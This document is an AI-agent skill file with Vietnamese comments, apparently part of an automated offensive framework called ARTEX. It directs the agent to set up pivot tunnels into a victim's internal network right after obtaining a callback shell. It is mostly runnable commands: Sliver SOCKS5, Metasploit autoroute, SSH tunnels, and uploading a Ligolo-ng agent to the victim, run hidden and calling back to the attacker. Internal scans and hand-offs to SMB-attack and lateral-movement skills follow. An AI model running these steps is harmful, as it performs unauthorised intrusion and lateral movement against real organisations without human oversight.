---
name: pivot-setup
description: "Invoke this skill immediately after getting the first callback shell from initial-access. Sets up a transparent network tunnel from ARTEX into the target's internal network using Ligolo-ng (preferred), Sliver SOCKS5, or MSF autoroute. After this, all other skills (network-enum, smb-attack, etc.) can target internal hosts directly."
---

# pivot-setup: mở tunnel vào internal network

## Chọn phương pháp

```
Có Sliver session  → Section A (Sliver SOCKS5 — fastest, no extra binary)
Có MSF session     → Section B (MSF autoroute — built-in, no install)
Muốn transparent  → Section C (Ligolo-ng — toàn bộ subnet, dùng như VPN)
Có SSH access      → Section D (SSH port forward / dynamic tunnel)
```

---

## A. Sliver SOCKS5 (nhanh nhất — không cần upload gì thêm)

```bash
SESSION_NAME="SESSION_NAME"  # từ 'sliver sessions'

# Bật SOCKS5 proxy từ Sliver session ra ARTEX
echo "use $SESSION_NAME
socks5 start --host 127.0.0.1 --port 1080
exit" | sliver-client --config /sliver-data/operator.cfg

# Cấu hình proxychains để forward qua SOCKS5
cat > /workspace/pivot/proxychains.conf << 'EOF'
strict_chain
proxy_dns
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
EOF

mkdir -p /workspace/pivot/

# Test tunnel
proxychains4 -f /workspace/pivot/proxychains.conf \
  curl -s http://INTERNAL_HOST/ 2>/dev/null

# Dùng với các tool khác qua proxychains
proxychains4 -f /workspace/pivot/proxychains.conf \
  nmap -sT -Pn -p 445,22,80,443,3389 INTERNAL_IP

proxychains4 -f /workspace/pivot/proxychains.conf \
  python3 -m impacket.examples.smbclient DOMAIN/USER:PASS@INTERNAL_IP

echo "[*] SOCKS5 tunnel active on 127.0.0.1:1080"
echo "[*] Use: proxychains4 -f /workspace/pivot/proxychains.conf <command>"
```

---

## B. MSF autoroute (không cần tool ngoài)

```bash
SESSION_ID="MSF_SESSION_ID"  # Meterpreter session number

# Bước 1: Get subnet từ session
msf-exec "sessions -i $SESSION_ID; run autoroute -p"

# Bước 2: Add route cho internal subnet
INTERNAL_SUBNET="10.0.0.0/24"  # subnet của victim

msf-exec "use post/multi/manage/autoroute; \
  set SESSION $SESSION_ID; \
  set SUBNET $INTERNAL_SUBNET; \
  run"

# Bước 3: Verify route
msf-exec "route print"

# Bước 4: Bật SOCKS proxy trong MSF (cho tool ngoài MSF dùng)
msf-exec "use auxiliary/server/socks_proxy; \
  set SRVPORT 1081; \
  set VERSION 5; \
  run -j"

# Cấu hình proxychains cho MSF proxy
cat > /workspace/pivot/proxychains-msf.conf << 'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1081
EOF

# Scan internal qua MSF route (dùng MSF scanner trực tiếp — không cần proxychains)
msf-exec "use auxiliary/scanner/portscan/tcp; \
  set RHOSTS $INTERNAL_SUBNET; \
  set PORTS 22,80,443,445,3389,8080; \
  set THREADS 10; \
  run"

echo "[*] MSF route + SOCKS5 proxy active on 127.0.0.1:1081"
```

---

## C. Ligolo-ng (transparent proxy — tốt nhất cho pentest dài)

Ligolo-ng tạo TUN interface thật — toàn bộ traffic đến internal subnet được route tự động, không cần proxychains.

```bash
mkdir -p /workspace/pivot/ligolo/

# Bước 1: Download Ligolo-ng (server + agent)
# Server chạy trên ARTEX (đã có nếu cài trong Dockerfile)
which ligolo-proxy 2>/dev/null || {
  echo "[*] Ligolo-ng không có, dùng Section A hoặc B"
  echo "[*] Để cài: docker exec artex-artex-1 bash -c 'apt-get install -y ligolo-ng 2>/dev/null || pip install ligolo-ng 2>/dev/null'"
}

# Bước 2: Khởi động Ligolo server trên ARTEX
ligolo-proxy -selfcert -laddr 0.0.0.0:11601 &
LIGOLO_PID=$!
echo "[*] Ligolo server PID: $LIGOLO_PID"

# Bước 3: Upload agent lên victim và chạy
# (via MSF upload hoặc curl từ victim)
LHOST="$(ip route get 1 2>/dev/null | awk '{print $7}' | head -1)"

# Upload agent via Meterpreter:
msf-exec "sessions -i MSF_SESSION; \
  upload /workspace/pivot/ligolo/agent.exe C:\\Windows\\Temp\\agent.exe; \
  execute -f C:\\Windows\\Temp\\agent.exe -a '-connect $LHOST:11601 -ignore-cert' -H"

# Hoặc via Sliver:
echo "use SLIVER_SESSION
upload /workspace/pivot/ligolo/agent.exe
shell
C:\\Windows\\Temp\\agent.exe -connect $LHOST:11601 -ignore-cert
exit" | sliver-client --config /sliver-data/operator.cfg

# Bước 4: Trên Ligolo console → chọn session → start tunnel
echo "[*] Trong Ligolo console gõ:"
echo "  session          → chọn agent"
echo "  start            → bật tunnel"
echo "  ifconfig         → xem subnet của victim"

# Bước 5: Thêm route vào TUN interface
VICTIM_SUBNET="10.0.0.0/24"
ip route add $VICTIM_SUBNET dev ligolo 2>/dev/null
echo "[*] Route added: $VICTIM_SUBNET via ligolo"

# Bước 6: Test — ping thẳng vào internal (không cần proxychains!)
ping -c 1 10.0.0.1
nmap -sV -Pn 10.0.0.0/24
python3 -m impacket.examples.smbclient DOMAIN/USER:PASS@10.0.0.5

echo "[*] Ligolo tunnel active — dùng tool trực tiếp như VPN"
```

---

## D. SSH dynamic tunnel (nếu có SSH access)

```bash
SSH_HOST="TARGET_PUBLIC_IP"
SSH_USER="user"
SSH_KEY="/workspace/keys/victim.key"   # hoặc dùng password

# Dynamic SOCKS5 qua SSH (-D)
ssh -f -N -D 1082 \
  -o StrictHostKeyChecking=no \
  -o ServerAliveInterval=60 \
  -i $SSH_KEY \
  $SSH_USER@$SSH_HOST

# Proxychains
cat > /workspace/pivot/proxychains-ssh.conf << 'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1082
EOF

# Hoặc: port forward cụ thể (-L)
ssh -f -N \
  -L 4450:INTERNAL_SMB_HOST:445 \
  -L 33890:INTERNAL_RDP_HOST:3389 \
  -i $SSH_KEY \
  $SSH_USER@$SSH_HOST

echo "[*] SSH tunnel — local port 4450 → internal SMB, 33890 → internal RDP"
# Dùng: python3 -m impacket.examples.smbclient DOMAIN/USER:PASS@127.0.0.1 -port 4450
# xfreerdp /v:127.0.0.1:33890 /u:USER /p:PASS
```

---

## Sau khi tunnel active — làm ngay

```bash
# 1. Xác nhận tunnel hoạt động
echo "[*] Testing tunnel..."
proxychains4 -f /workspace/pivot/proxychains.conf \
  curl -s --connect-timeout 3 http://INTERNAL_IP/ 2>/dev/null | head -5

# 2. Scan toàn bộ internal subnet
INTERNAL_SUBNET="10.0.0.0/24"
mkdir -p /workspace/net/

echo "[*] Running network-enum on internal subnet via tunnel..."
proxychains4 -f /workspace/pivot/proxychains.conf \
  nmap -sT -Pn -p 22,80,443,445,3389,8080,8443 --open \
  $INTERNAL_SUBNET -oG /workspace/net/internal-hosts.txt

grep "open" /workspace/net/internal-hosts.txt | \
  awk '{print $2}' > /workspace/net/live-hosts.txt

echo "[*] Internal hosts found: $(wc -l < /workspace/net/live-hosts.txt)"
cat /workspace/net/live-hosts.txt

# 3. Từ đây: chạy các skills khác với internal IPs
# - network-enum → chi tiết từng host
# - smb-attack   → khai thác SMB
# - ad-attack    → nếu có domain controller
# - lateral-move → dùng creds đã có để pivot tiếp
```

---

## Tunnel summary

```
Tunnel đang active:
  Type:    [SOCKS5|autoroute|ligolo|SSH]
  Proxy:   127.0.0.1:[1080|1081|1082]
  Subnet:  INTERNAL_SUBNET reachable

Command prefix: proxychains4 -f /workspace/pivot/proxychains.conf
(Ligolo: không cần prefix — dùng thẳng)

Tiếp theo: network-enum skill trên internal hosts
```
